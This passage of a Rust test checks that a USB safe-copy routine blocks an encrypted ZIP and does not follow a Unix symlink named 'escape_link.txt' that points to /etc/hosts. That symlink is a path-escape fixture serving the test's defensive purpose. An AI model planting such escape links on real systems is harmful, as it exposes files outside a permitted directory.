    assert!(q_dest.ends_with(".quarantined"));

    // 4. Encrypted ZIP blocked during safe_copy & Unix symlink never followed
    fs::write(usb_dir.path().join("locked.zip"), &enc_zip).unwrap();
    #[cfg(unix)]
    {
        let _ = std::os::unix::fs::symlink("/etc/hosts", usb_dir.path().join("escape_link.txt"));
    }
    let copy_rep =
        safe_copy_from_usb(usb_dir.path(), dest_dir.path(), &SafeCopyOptions::default()).unwrap();
    assert_eq!(copy_rep.copied_count, 1); // keep.txt only
    assert_eq!(copy_rep.blocked_count, 1); // locked.zip
    assert!(dest_dir.path().join("keep.txt").exists());
    assert!(!dest_dir.path().join("locked.zip").exists());
    assert!(!dest_dir.path().join("escape_link.txt").exists());
}

